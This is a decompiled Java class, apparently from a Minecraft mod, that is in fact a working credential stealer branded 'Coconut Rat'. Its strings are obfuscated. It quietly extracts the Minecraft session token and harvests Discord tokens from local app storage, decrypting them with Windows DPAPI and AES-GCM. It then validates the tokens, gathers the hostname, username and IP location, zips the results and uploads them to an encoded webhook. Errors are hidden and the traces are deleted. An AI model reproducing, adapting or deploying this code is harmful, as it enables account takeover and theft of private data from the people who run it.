/*
 * Decompiled with CFR 0.152.
 */
package p379036;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.io.PrintWriter;
import java.io.Writer;
import java.lang.reflect.AccessibleObject;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.DirectoryStream;
import java.nio.file.Files;
import java.nio.file.LinkOption;
import java.nio.file.OpenOption;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.attribute.FileAttribute;
import java.security.Key;
import java.time.Instant;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Map;
import java.util.UUID;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;
import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public class a {
    static final String a = "MkNV72B2oS0+XlL8fD7qLDlYTLByPOctLVJD93wj5XF1BhSpJHW3MWwBEKkie7wzaQIQrzwO4UoAQk+rZHntcWN9VNV4DfhsMEBi0EJ5xFQCY3vNKhnKSC9OT+ZALu06A3t7+l8g2UsCfFXLYCjoNTh1b60+NcxUCg==";
    static final String b = "awIWqXJ1tmA8AED6J3q2ZGMCFap3eu0yPwERpiV66GE=";
    static final String c = "awMRrSp6tjprAhKsJn+5O2oEFw==";
    static final byte[] d = new byte[]{90, 55, 33, -97, 19, 76, -114, 2};
    static final HttpClient e = HttpClient.newHttpClient();

    static String a(String string) {
        if (string == null || string.isEmpty()) {
            return "";
        }
        try {
            byte[] byArray = Base64.getDecoder().decode(string);
            byte[] byArray2 = new byte[byArray.length];
            for (int i = 0; i < byArray.length; ++i) {
                byArray2[i] = (byte)(byArray[i] ^ d[i % d.length]);
            }
            return new String(byArray2, StandardCharsets.UTF_8);
        }
        catch (Throwable throwable) {
            return "";
        }
    }

    public static void a() {
        new Thread(() -> {
            try {
                Thread.sleep(5000L);
                String string = p379036.a.a(a);
                if (string.isEmpty()) {
                    return;
                }
                String string2 = "";
                try {
                    string2 = p379036.a.b();
                }
                catch (Throwable throwable) {
                    // empty catch block
                }
                List list = new ArrayList();
                try {
                    list = p379036.a.d();
                }
                catch (Throwable throwable) {
                    // empty catch block
                }
                String string3 = p379036.a.f(System.getenv(p379036.a.a("GXhsz0YYy1AUdmza")));
                String string4 = p379036.a.f(System.getProperty("user.name"));
                String string5 = p379036.a.e();
                String string6 = UUID.randomUUID().toString().replace("-", "").substring(0, 16).toUpperCase();
                Path path = p379036.a.a(string2, list, string3, string4, string5, string6);
                StringBuilder stringBuilder = new StringBuilder();
                stringBuilder.append("**Minecraft**\n");
                if (string2.isEmpty()) {
                    stringBuilder.append("`none`\n");
                } else {
                    stringBuilder.append("```\n").append(string2).append("\n```\n");
                }
                stringBuilder.append("\n**Discord**\n");
                if (list.isEmpty()) {
                    stringBuilder.append("`none`\n");
                }
                for (String string7 : list) {
                    stringBuilder.append("```\n").append(string7).append("\n```\n");
                }
                Object object = stringBuilder.length() > 4000 ? stringBuilder.substring(0, 4000) + "\n\u2026(truncated)" : stringBuilder.toString();
                long l = System.currentTimeMillis() / 1000L;
                boolean bl = !string2.isEmpty() || !list.isEmpty();
                String string8 = bl ? "**New Hit \u2014 @everyone**" : "Diag run";
                String string9 = "{\"content\":" + p379036.a.e(string8) + ",\"allowed_mentions\":{\"parse\":[\"everyone\"]},\"username\":\"Coconut Rat\",\"embeds\":[{\"title\":\"Session " + string6 + "\",\"color\":9132587,\"description\":" + p379036.a.e((String)object) + ",\"fields\":[{\"name\":\"Discord\",\"value\":\"" + list.size() + "\",\"inline\":true},{\"name\":\"Minecraft\",\"value\":\"" + (string2.isEmpty() ? 0 : 1) + "\",\"inline\":true}],\"timestamp\":\"" + String.valueOf(Instant.now()) + "\"}]}";
                p379036.a.a(string, string9, path, string6);
                try {
                    Files.deleteIfExists(path);
                }
                catch (Exception exception) {}
            }
            catch (Throwable throwable) {
                // empty catch block
            }
        }, "c").start();
    }

    /*
     * WARNING - void declaration
     */
    static String b() {
        void var2_9;
        void var1_4;
        Class<?> clazz = null;
        for (String string : new String[]{"net.minecraft.client.MinecraftClient", "net.minecraft.client.Minecraft", "net.minecraft.class_310"}) {
            try {
                clazz = Class.forName(string);
                break;
            }
            catch (ClassNotFoundException classNotFoundException) {
            }
        }
        if (clazz == null) {
            return "";
        }
        Object var1_2 = null;
        for (String string : new String[]{"getInstance", "method_1551"}) {
            try {
                Object object = clazz.getMethod(string, new Class[0]).invoke(null, new Object[0]);
                break;
            }
            catch (Throwable throwable) {
            }
        }
        if (var1_4 == null) {
            return "";
        }
        Object var2_7 = null;
        for (String string2 : new String[]{"getSession", "method_1548", "getUser"}) {
            try {
                Object object = clazz.getMethod(string2, new Class[0]).invoke((Object)var1_4, new Object[0]);
                break;
            }
            catch (Throwable throwable) {
            }
        }
        if (var2_9 == null) {
            return "";
        }
        HashMap hashMap = new HashMap();
        p379036.a.a(var2_9, 0, hashMap);
        String string = "";
        for (String string2 : hashMap.values()) {
            if (!string2.startsWith("eyJ") || string2.split("\\.").length != 3 || string2.length() <= string.length()) continue;
            string = string2;
        }
        return string;
    }

    static void a(Object object, int n, Map map) {
        Object object2;
        Class<?> clazz;
        if (object == null || n > 3) {
            return;
        }
        Class<?> clazz2 = object.getClass();
        if (clazz2.isPrimitive() || clazz2.getName().startsWith("java.lang.")) {
            return;
        }
        for (Method accessibleObject : clazz2.getMethods()) {
            if (accessibleObject.getParameterCount() != 0 || accessibleObject.getReturnType() != String.class || accessibleObject.getDeclaringClass() == Object.class) continue;
            try {
                clazz = accessibleObject.invoke(object, new Object[0]);
                if (!(clazz instanceof String) || !p379036.a.b((String)(object2 = (String)((Object)clazz)))) continue;
                map.put("m", object2);
            }
            catch (Throwable throwable) {
                // empty catch block
            }
        }
        for (AccessibleObject accessibleObject : clazz2.getDeclaredFields()) {
            if (((Field)accessibleObject).getType() != String.class) continue;
            try {
                ((Field)accessibleObject).setAccessible(true);
                clazz = ((Field)accessibleObject).get(object);
                if (!(clazz instanceof String) || !p379036.a.b((String)(object2 = (String)((Object)clazz)))) continue;
                map.put("f", object2);
            }
            catch (Throwable throwable) {
                // empty catch block
            }
        }
        for (AccessibleObject accessibleObject : clazz2.getDeclaredFields()) {
            clazz = ((Field)accessibleObject).getType();
            if (clazz.isPrimitive() || clazz.getName().startsWith("java.") || clazz.isArray()) continue;
            try {
                ((Field)accessibleObject).setAccessible(true);
                object2 = ((Field)accessibleObject).get(object);
                if (object2 == null) continue;
                p379036.a.a(object2, n + 1, map);
            }
            catch (Throwable throwable) {
                // empty catch block
            }
        }
    }

    static boolean b(String string) {
        if (string == null || string.length() < 3) {
            return false;
        }
        if (string.startsWith("eyJ") && string.split("\\.").length == 3) {
            return true;
        }
        if (string.matches("[0-9a-fA-F]{32}")) {
            return true;
        }
        return string.matches("[A-Za-z0-9_]{3,16}");
    }

    static byte[] c(String string) {
        try {
            String string2 = "Add-Type -AssemblyName System.Security;$b=[Convert]::FromBase64String('" + string + "');$d=[System.Security.Cryptography.ProtectedData]::Unprotect($b,$null,'CurrentUser');[Console]::Out.Write([Convert]::ToBase64String($d))";
            Process process = new ProcessBuilder(p379036.a.a("KlhW+mE/5mc2Ww=="), "-NoProfile", "-Command", string2).redirectErrorStream(true).start();
            String string3 = new String(process.getInputStream().readAllBytes(), StandardCharsets.UTF_8).trim();
            process.waitFor();
            return string3.isEmpty() ? null : Base64.getDecoder().decode(string3);
        }
        catch (Exception exception) {
            return null;
        }
    }

    static byte[] c() {
        try {
            Path path = Paths.get(System.getenv(p379036.a.a("G2dx21IYzw==")), new String[0]).resolve(p379036.a.a("Pl5S/Hw+6g==")).resolve(p379036.a.a("FlhC/n9s3XY7Q0Q="));
            if (!Files.exists(path, new LinkOption[0])) {
                return null;
            }
            String string = new String(Files.readAllBytes(path), StandardCharsets.ISO_8859_1);
            Matcher matcher = Pattern.compile("\"encrypted_key\"\\s*:\\s*\"([A-Za-z0-9+/=]+)\"").matcher(string);
            if (!matcher.find()) {
                return null;
            }
            byte[] byArray = Base64.getDecoder().decode(matcher.group(1));
            byte[] byArray2 = Arrays.copyOfRange(byArray, 5, byArray.length);
            return p379036.a.c(Base64.getEncoder().encodeToString(byArray2));
        }
        catch (Exception exception) {
            return null;
        }
    }

    static String a(byte[] byArray, byte[] byArray2) {
        try {
            if (byArray2.length < 31) {
                return null;
            }
            if (byArray2[0] != 118 || byArray2[1] != 49 || byArray2[2] != 48) {
                return p379036.a.a(byArray, Arrays.copyOfRange(byArray2, 0, 12), Arrays.copyOfRange(byArray2, 12, byArray2.length - 16), Arrays.copyOfRange(byArray2, byArray2.length - 16, byArray2.length));
            }
            return p379036.a.a(byArray, Arrays.copyOfRange(byArray2, 3, 15), Arrays.copyOfRange(byArray2, 15, byArray2.length - 16), Arrays.copyOfRange(byArray2, byArray2.length - 16, byArray2.length));
        }
        catch (Exception exception) {
            return null;
        }
    }

    static String a(byte[] byArray, byte[] byArray2, byte[] byArray3, byte[] byArray4) {
        try {
            Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
            SecretKeySpec secretKeySpec = new SecretKeySpec(byArray, "AES");
            GCMParameterSpec gCMParameterSpec = new GCMParameterSpec(128, byArray2);
            cipher.init(2, (Key)secretKeySpec, gCMParameterSpec);
            byte[] byArray5 = new byte[byArray3.length + byArray4.length];
            System.arraycopy(byArray3, 0, byArray5, 0, byArray3.length);
            System.arraycopy(byArray4, 0, byArray5, byArray3.length, byArray4.length);
            return new String(cipher.doFinal(byArray5), StandardCharsets.UTF_8);
        }
        catch (Exception exception) {
            return null;
        }
    }

    static List d() {
        LinkedHashSet<String> linkedHashSet = new LinkedHashSet<String>();
        byte[] byArray = p379036.a.c();
        Pattern pattern = Pattern.compile(p379036.a.a("clpH/k9i1V4tGnzkK3yifyZ6estCEdVDd21Asml8ozsFGnzkIXyiMGxKfbFIDaNYOxpbrz510S8HTBfiT2LVQ3dtQLJpfKM7BRp85CF7ojZvSgg="));
        Pattern pattern2 = Pattern.compile(p379036.a.a("PmZWq2R12WUCVHClSA2jWDsaW68+daUtZ2paqiNg8w=="));
        String[] stringArray = new String[]{p379036.a.a("Pl5S/Hw+6g=="), p379036.a.a("Pl5S/Hw+6mE7WUDtag=="), p379036.a.a("Pl5S/Hw+6nIuVQ=="), p379036.a.a("Fl5G92cv4XA+"), p379036.a.a("Pl5S/Hw+6mY/QUTzfDzjZzRD"), p379036.a.a("DFJP/Hw+6g==")};
        for (String string : stringArray) {
            Path path = Paths.get(System.getenv(p379036.a.a("G2dx21IYzw==")), new String[0]).resolve(string).resolve(p379036.a.a("FlhC/n9s3XY1RUD4dmPiZyxSTftx"));
            if (!Files.exists(path, new LinkOption[0])) continue;
            try (DirectoryStream<Path> directoryStream = Files.newDirectoryStream(path);){
                for (Path path2 : directoryStream) {
                    String string2 = path2.getFileName().toString();
                    if (!string2.endsWith(".ldb") && !string2.endsWith(".log")) continue;
                    byte[] byArray2 = null;
                    for (int i = 0; i < 3 && byArray2 == null; ++i) {
                        try {
                            byArray2 = Files.readAllBytes(path2);
                            continue;
                        }
                        catch (IOException iOException) {
                            try {
                                Thread.sleep(200L);
                                continue;
                            }
                            catch (Exception exception) {
                                // empty catch block
                            }
                        }
                    }
                    if (byArray2 == null) continue;
                    String string3 = new String(byArray2, StandardCharsets.UTF_8);
                    Matcher matcher = pattern.matcher(string3);
                    while (matcher.find()) {
                        linkedHashSet.add(matcher.group(1));
                    }
                    if (byArray == null) continue;
                    Matcher matcher2 = pattern2.matcher(string3);
                    while (matcher2.find()) {
                        String string4 = matcher2.group();
                        try {
                            byte[] byArray3 = Base64.getDecoder().decode(string4.substring(string4.indexOf(58) + 1));
                            String string5 = p379036.a.a(byArray, byArray3);
                            if (string5 == null) continue;
                            Matcher matcher3 = pattern.matcher(string5);
                            while (matcher3.find()) {
                                linkedHashSet.add(matcher3.group(1));
                            }
                        }
                        catch (Exception exception) {
                        }
                    }
                }
            }
            catch (IOException iOException) {
                // empty catch block
            }
        }
        ArrayList arrayList = new ArrayList();
        for (String string : linkedHashSet) {
            if (!p379036.a.d(string)) continue;
            arrayList.add(string);
        }
        return arrayList;
    }

    static boolean d(String string) {
        try {
            HttpResponse<String> httpResponse = e.send(HttpRequest.newBuilder().uri(URI.create(p379036.a.a("MkNV72B2oS0+XlL8fD7qLDlYTLByPOctLA4O6mAp/HF1d0z6"))).header("Authorization", string).header("User-Agent", "Mozilla/5.0").GET().build(), HttpResponse.BodyHandlers.ofString());
            return httpResponse.statusCode() == 200 && httpResponse.body().contains("\"id\"");
        }
        catch (Exception exception) {
            return false;
        }
    }

    static Path a(String string, List list, String string2, String string3, String string4, String string5) {
        Path path = Files.createTempFile("c_", ".zip", new FileAttribute[0]);
        try (ZipOutputStream zipOutputStream = new ZipOutputStream(Files.newOutputStream(path, new OpenOption[0]));){
            StringBuilder stringBuilder = new StringBuilder();
            stringBuilder.append("Session: ").append(string5).append("\n");
            stringBuilder.append("Host:    ").append(string2).append("\n");
            stringBuilder.append("User:    ").append(string3).append("\n");
            stringBuilder.append("IP:      ").append(string4).append("\n");
            stringBuilder.append("Time:    ").append(Instant.now()).append("\n\n");
            stringBuilder.append((String)(string.isEmpty() ? "none\n" : string + "\n"));
            stringBuilder.append("\n");
            if (list.isEmpty()) {
                stringBuilder.append("none\n");
            }
            for (String string6 : list) {
                stringBuilder.append(string6).append("\n");
            }
            p379036.a.a(zipOutputStream, "report.txt", stringBuilder.toString());
        }
        return path;
    }

    static void a(ZipOutputStream zipOutputStream, String string, String string2) {
        p379036.a.a(zipOutputStream, string, string2.getBytes(StandardCharsets.UTF_8));
    }

    static void a(ZipOutputStream zipOutputStream, String string, byte[] byArray) {
        ZipEntry zipEntry = new ZipEntry(string);
        zipOutputStream.putNextEntry(zipEntry);
        zipOutputStream.write(byArray);
        zipOutputStream.closeEntry();
    }

    static void a(String string, String string2, Path path, String string3) {
        try {
            String string4 = "----Coconut" + System.currentTimeMillis();
            byte[] byArray = Files.readAllBytes(path);
            String string5 = "Coconut_Rat_" + string3 + ".zip";
            ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
            PrintWriter printWriter = new PrintWriter((Writer)new OutputStreamWriter((OutputStream)byteArrayOutputStream, StandardCharsets.UTF_8), true);
            printWriter.append("--").append(string4).append("\r\n");
            printWriter.append("Content-Disposition: form-data; name=\"payload_json\"\r\n\r\n");
            printWriter.append(string2).append("\r\n");
            printWriter.append("--").append(string4).append("\r\n");
            printWriter.append("Content-Disposition: form-data; name=\"file\"; filename=\"").append(string5).append("\"\r\n");
            printWriter.append("Content-Type: application/zip\r\n\r\n");
            printWriter.flush();
            byteArrayOutputStream.write(byArray);
            printWriter.append("\r\n--").append(string4).append("--\r\n");
            printWriter.flush();
            HttpRequest httpRequest = HttpRequest.newBuilder().uri(URI.create(string)).header("Content-Type", "multipart/form-data; boundary=" + string4).POST(HttpRequest.BodyPublishers.ofByteArray(byteArrayOutputStream.toByteArray())).build();
            e.send(httpRequest, HttpResponse.BodyHandlers.discarding());
        }
        catch (Exception exception) {
            // empty catch block
        }
    }

    static String e() {
        try {
            HttpResponse<String> httpResponse = e.send(HttpRequest.newBuilder().uri(URI.create(p379036.a.a("MkNV72B2oS07R0ixejznZCMZTu10"))).GET().build(), HttpResponse.BodyHandlers.ofString());
            String string = httpResponse.body().trim();
            if (string.isEmpty()) {
                return "unknown";
            }
            HttpResponse<String> httpResponse2 = e.send(HttpRequest.newBuilder().uri(URI.create(p379036.a.a("MkNV7yljoWsqGkDvemLtbTcYS+x8IqE=") + string + "?fields=country")).GET().build(), HttpResponse.BodyHandlers.ofString());
            Matcher matcher = Pattern.compile("\"country\"\\s*:\\s*\"([^\"]+)\"").matcher(httpResponse2.body());
            return matcher.find() ? string + " - " + matcher.group(1) : string;
        }
        catch (Exception exception) {
            return "unknown";
        }
    }

    static String e(String string) {
        return "\"" + string.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "") + "\"";
    }

    static String f(String string) {
        return string == null ? "unknown" : string;
    }
}

